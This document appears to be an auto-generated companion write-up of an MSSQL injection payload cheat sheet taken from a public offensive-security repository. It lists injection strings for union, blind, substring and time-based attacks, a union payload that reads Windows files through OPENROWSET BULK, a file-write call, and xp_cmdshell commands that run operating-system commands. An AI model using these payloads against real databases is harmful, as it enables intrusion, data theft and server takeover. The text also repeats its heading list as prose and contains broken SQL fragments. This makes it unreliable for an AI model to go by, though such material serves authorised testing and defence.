# MSSQL Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2981014BA7EABCD4`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: SQL Injection/MSSQL Injection.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/MSSQL%20Injection.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

MSSQL Default Databases MSSQL Comments MSSQL Enumeration MSSQL List Databases MSSQL List Tables MSSQL List Columns MSSQL Union Based MSSQL Error Based MSSQL Blind Based MSSQL Blind With Substring Equivalent MSSQL Time Based MSSQL Stacked Query MSSQL File Manipulation MSSQL Read File MSSQL Write File MSSQL Command Execution XP_CMDSHELL Python Script MSSQL Out of Band MSSQL DNS Exfiltration MSSQL UNC Path MSSQL Trusted Links MSSQL Privileges MSSQL List Permissions MSSQL Make User DBA MSSQL Database Credentials MSSQL OPSEC References

## Concept

MSSQL Default Databases MSSQL Comments MSSQL Enumeration MSSQL List Databases MSSQL List Tables MSSQL List Columns MSSQL Union Based MSSQL Error Based MSSQL Blind Based MSSQL Blind With Substring Equivalent MSSQL Time Based MSSQL Stacked Query MSSQL File Manipulation MSSQL Read File MSSQL Write File MSSQL Command Execution XP_CMDSHELL Python Script MSSQL Out of Band MSSQL DNS Exfiltration MSSQL UNC Path MSSQL Trusted Links MSSQL Privileges MSSQL List Permissions MSSQL Make User DBA MSSQL Database Credentials MSSQL OPSEC References

## Objective

Listing effective permissions of current user on the server. SELECT * FROM fn_my_permissions(NULL, 'SERVER'); Listing effective permissions of current user on the database. SELECT * FROM fn_my_permissions (NULL, 'DATABASE'); Listing effective permissions of current user on a view. SELECT * FROM fn_my_permissions('Sales.vIndividualCustomer', 'OBJECT') ORDER BY subentity_name, permission_name; Check if current user is a member of the specified server role. possible roles: sysadmin, serveradmin, dbcreator, setupadmin, bulkadmin, securityadmin, diskadmin, public, processadmin SELECT is_srvrolemember('sysadmin');

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- MSSQL List Databases
- MSSQL List Tables
- MSSQL List Columns
- MSSQL Blind Based

## Tools

python, file, hashcat

## Phases

### analysis: MSSQL List Databases

Perform the documented MSSQL List Databases step.

Documented artifact:
SELECT name FROM master..sysdatabases;
SELECT name FROM master.sys.databases;

-- for N = 0, 1, 2, …
SELECT DB_NAME(N); 

-- Change delimiter value such as ', ' to anything else you want => master, tempdb, model, msdb 
-- (Only works in MSSQL 2017+)
SELECT STRING_AGG(name, ', ') FROM master..sysdatabases;

### analysis: MSSQL List Tables

Perform the documented MSSQL List Tables step.

Documented artifact:
-- use xtype = 'V' for views
SELECT name FROM master..sysobjects WHERE xtype = 'U';
SELECT name FROM ..sysobjects WHERE xtype='U'
SELECT name FROM someotherdb..sysobjects WHERE xtype = 'U';

-- list column names and types for master..sometable
SELECT master..syscolumns.name, TYPE_NAME(master..syscolumns.xtype) FROM master..syscolumns, master..sysobjects WHERE master..syscolumns.id=master..sysobjects.id AND master..sysobjects.name='sometable';

SELECT table_catalog, table_name FROM information_schema.columns
SELECT table_name FROM information_schema.tables WHERE table_catalog=''

-- Change delimiter value such as ', ' to anything else you want => trace_xe_action_map, trace_xe_event_map, spt_fallback_db, spt_fallback_dev, spt_fallback_usg, spt_monitor, MSreplication_options  (Only works in MSSQL 2017+)
SELECT STRING_AGG(name, ', ') FROM master..sysobjects WHERE xtype = 'U';

### analysis: MSSQL List Columns

Perform the documented MSSQL List Columns step.

Documented artifact:
-- for the current DB only
SELECT name FROM syscolumns WHERE id = (SELECT id FROM sysobjects WHERE name = 'mytable');

-- list column names and types for master..sometable
SELECT master..syscolumns.name, TYPE_NAME(master..syscolumns.xtype) FROM master..syscolumns, master..sysobjects WHERE master..syscolumns.id=master..sysobjects.id AND master..sysobjects.name='sometable'; 

SELECT table_catalog, column_name FROM information_schema.columns

SELECT COL_NAME(OBJECT_ID('.'), )

### analysis: MSSQL Blind Based

Perform the documented MSSQL Blind Based step.

Documented artifact:
AND LEN(SELECT TOP 1 username FROM tblusers)=5 ; -- -

### analysis: MSSQL Blind Based (command 2)

Perform the documented MSSQL Blind Based step.

Documented artifact:
SELECT @@version WHERE @@version LIKE '%12.0.2000.8%'
WITH data AS (SELECT (ROW_NUMBER() OVER (ORDER BY message)) as row,* FROM log_table)
SELECT message FROM data WHERE row = 1 and message like 't%'

### analysis: MSSQL Blind With Substring Equivalent

Examples:

Documented artifact:
AND ASCII(SUBSTRING(SELECT TOP 1 username FROM tblusers),1,1)=97
AND UNICODE(SUBSTRING((SELECT 'A'),1,1))>64-- 
AND SELECT SUBSTRING(table_name,1,1) FROM information_schema.tables > 'A'
AND ISNULL(ASCII(SUBSTRING(CAST((SELECT LOWER(db_name(0)))AS varchar(8000)),1,1)),0)>90

### analysis: MSSQL Time Based

In a time-based blind SQL injection attack, an attacker injects a payload that uses WAITFOR DELAY to make the database pause for a certain period. The attacker then observes the response time to infer whether the injected payload executed successfully or not.

Documented artifact:
ProductID=1;waitfor delay '0:0:10'--
ProductID=1);waitfor delay '0:0:10'--
ProductID=1';waitfor delay '0:0:10'--
ProductID=1');waitfor delay '0:0:10'--
ProductID=1));waitfor delay '0:0:10'--

### analysis: MSSQL Time Based (command 2)

In a time-based blind SQL injection attack, an attacker injects a payload that uses WAITFOR DELAY to make the database pause for a certain period. The attacker then observes the response time to infer whether the injected payload executed successfully or not.

Documented artifact:
IF([INFERENCE]) WAITFOR DELAY '0:0:[SLEEPTIME]'
IF 1=1 WAITFOR DELAY '0:0:5' ELSE WAITFOR DELAY '0:0:0';

### analysis: MSSQL Read File

Permissions: The BULK option requires the ADMINISTER BULK OPERATIONS or the ADMINISTER DATABASE BULK OPERATIONS permission. Example:

Documented artifact:
OPENROWSET(BULK 'C:\path\to\file', SINGLE_CLOB)

### analysis: MSSQL Read File (command 2)

Permissions: The BULK option requires the ADMINISTER BULK OPERATIONS or the ADMINISTER DATABASE BULK OPERATIONS permission. Example:

Documented artifact:
-1 union select null,(select x from OpenRowset(BULK 'C:\Windows\win.ini',SINGLE_CLOB) R(x)),null,null

### analysis: MSSQL Write File

Perform the documented MSSQL Write File step.

Documented artifact:
execute spWriteStringToFile 'contents', 'C:\path\to\', 'file'

### exploitation: XP_CMDSHELL

xp_cmdshell is a system stored procedure in Microsoft SQL Server that allows you to run operating system commands directly from within T-SQL (Transact-SQL). If you need to reactivate xp_cmdshell, it is disabled by default in SQL Server 2005.

Documented artifact:
EXEC xp_cmdshell "net user";
EXEC master.dbo.xp_cmdshell 'cmd.exe dir c:';
EXEC master.dbo.xp_cmdshell 'ping 127.0.0.1';

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `SQL Injection/MSSQL Injection.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/SQL%20Injection/MSSQL%20Injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
